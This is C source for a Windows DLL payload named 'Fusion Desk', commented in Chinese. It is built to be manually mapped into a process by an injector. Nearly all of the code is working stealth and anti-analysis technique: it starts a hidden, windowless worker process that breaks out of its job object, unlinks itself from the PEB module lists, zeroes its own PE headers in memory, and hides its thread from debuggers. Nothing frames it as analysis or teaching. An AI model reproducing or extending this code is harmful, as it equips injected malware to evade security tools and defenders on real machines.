/* Fusion Desk 手动映射载荷：无 CRT，不经过 LoadLibrary，不进入 PEB 模块链。
 * 由注入器 stub 调用 DllMain：拉起隐藏工作进程 -> 写入 ack -> 摘链、擦头 -> 写入 done。 */
#include <windows.h>

typedef struct {
    unsigned long long magic;        /* 上下文魔数 */
    unsigned long long ack;          /* 核心步骤完成标记 */
    unsigned long long workerPid;    /* 隐藏工作进程 PID */
    unsigned long long flags;
    unsigned long long parentPid;
    wchar_t workerPath[520];
    unsigned long long stackAlign;   /* stub 调用前 RSP 低 4 位，应为 0 */
    unsigned long long done;         /* 全部步骤完成标记 */
} PayloadContext;

#define CTX_MAGIC 0x4C504E4F49535546ULL /* FUSIONPL */
#define CTX_ACK_XOR 0x5A5A5A5A5A5A5A5AULL
#define CTX_DONE_XOR 0x3C3C3C3C3C3C3C3CULL
#define FLAG_SPAWN_WORKER 1ULL
#define FLAG_MANUAL_MAP 2ULL
#define FLAG_ERASE_HEADERS 4ULL
#define FLAG_HIDE_THREAD 8ULL
#define THREAD_HIDE_FROM_DEBUGGER 0x11

void *memset(void *dst, int value, size_t count)
{
    unsigned char *p = (unsigned char *)dst;
    while (count--) *p++ = (unsigned char)value;
    return dst;
}

void *memcpy(void *dst, const void *src, size_t count)
{
    unsigned char *d = (unsigned char *)dst;
    const unsigned char *s = (const unsigned char *)src;
    while (count--) *d++ = *s++;
    return dst;
}

static void HideCurrentThread(void)
{
    typedef LONG (NTAPI *NtSetInformationThreadFn)(HANDLE, ULONG, PVOID, ULONG);
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return;
    NtSetInformationThreadFn hide = (NtSetInformationThreadFn)GetProcAddress(ntdll, "NtSetInformationThread");
    if (hide) hide(GetCurrentThread(), THREAD_HIDE_FROM_DEBUGGER, 0, 0);
}

/* 若载荷来自 LoadLibrary 则从 PEB 三条模块链摘除；手动映射时不在链上，自然跳过。 */
static void UnlinkSelf(HMODULE module)
{
    unsigned char *peb = (unsigned char *)__readgsqword(0x60);
    if (!peb || !module) return;
    unsigned char *ldr = *(unsigned char **)(peb + 0x18);
    if (!ldr) return;
    for (int list = 0; list < 3; ++list)
    {
        LIST_ENTRY *head = (LIST_ENTRY *)(ldr + 0x10 + list * 0x10);
        LIST_ENTRY *cur = head->Flink;
        while (cur != head)
        {
            LIST_ENTRY *next = cur->Flink;
            unsigned char *entry = (unsigned char *)cur - list * 0x10;
            if (*(HMODULE *)(entry + 0x30) == module)
            {
                cur->Blink->Flink = cur->Flink;
                cur->Flink->Blink = cur->Blink;
            }
            cur = next;
        }
    }
}

static int AppendText(wchar_t *dst, int pos, const wchar_t *src)
{
    while (*src) dst[pos++] = *src++;
    return pos;
}

static int AppendNumber(wchar_t *dst, int pos, unsigned long value)
{
    wchar_t digits[16];
    int n = 0;
    do { digits[n++] = (wchar_t)(L'0' + value % 10); value /= 10; } while (value);
    while (n) dst[pos++] = digits[--n];
    return pos;
}

/* 以当前进程为父进程拉起伪装子进程，脱离 Job，无窗口无控制台。 */
static void SpawnHiddenWorker(PayloadContext *ctx)
{
    if (!ctx->workerPath[0]) return;
    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(0, 1, 0, &attrSize);
    unsigned long long attrStore[24];
    LPPROC_THREAD_ATTRIBUTE_LIST attrs = (LPPROC_THREAD_ATTRIBUTE_LIST)attrStore;
    if (attrSize > sizeof(attrStore) || !InitializeProcThreadAttributeList(attrs, 1, 0, &attrSize))
        return;

    HANDLE parent = GetCurrentProcess();
    if (!UpdateProcThreadAttribute(attrs, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &parent, sizeof(parent), 0, 0))
    {
        DeleteProcThreadAttributeList(attrs);
        return;
    }

    STARTUPINFOEXW si;
    memset(&si, 0, sizeof(si));
    si.StartupInfo.cb = sizeof(si);
    si.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
    si.StartupInfo.wShowWindow = SW_HIDE;
    si.lpAttributeList = attrs;

    wchar_t cmd[600];
    int n = 0;
    cmd[n++] = L'"';
    n = AppendText(cmd, n, ctx->workerPath);
    cmd[n++] = L'"';
    n = AppendText(cmd, n, L" -Embedding ");
    n = AppendNumber(cmd, n, GetCurrentProcessId());
    cmd[n] = 0;

    PROCESS_INFORMATION pi;
    memset(&pi, 0, sizeof(pi));
    DWORD flags = CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT | CREATE_BREAKAWAY_FROM_JOB;
    BOOL ok = CreateProcessW(ctx->workerPath, cmd, 0, 0, FALSE, flags, 0, 0, &si.StartupInfo, &pi);
    if (!ok)
    {
        flags = CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT;
        ok = CreateProcessW(ctx->workerPath, cmd, 0, 0, FALSE, flags, 0, 0, &si.StartupInfo, &pi);
    }
    if (ok)
    {
        ctx->workerPid = pi.dwProcessId;
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    DeleteProcThreadAttributeList(attrs);
}

/* 镜像首 4 KB（MZ/PE 头和节表）清零。 */
static void EraseHeaders(HMODULE module)
{
    DWORD old;
    if (VirtualProtect((void *)module, 0x1000, PAGE_READWRITE, &old))
    {
        unsigned char *p = (unsigned char *)module;
        for (int i = 0; i < 0x1000; ++i) p[i] = 0;
        VirtualProtect((void *)module, 0x1000, old, &old);
    }
}

BOOL WINAPI DllMain(HINSTANCE module, DWORD reason, LPVOID reserved)
{
    if (reason != DLL_PROCESS_ATTACH) return TRUE;
    PayloadContext *ctx = (PayloadContext *)reserved;
    unsigned long long flags = 0;
    int valid = ctx && ctx->magic == CTX_MAGIC;
    if (valid)
    {
        flags = ctx->flags;
        if (flags & FLAG_SPAWN_WORKER) SpawnHiddenWorker(ctx);
        ctx->ack = CTX_MAGIC ^ CTX_ACK_XOR;
    }
    UnlinkSelf(module);
    if (flags & FLAG_ERASE_HEADERS) EraseHeaders(module);
    if (flags & FLAG_HIDE_THREAD) HideCurrentThread();
    if (valid) ctx->done = CTX_MAGIC ^ CTX_DONE_XOR;
    return TRUE;
}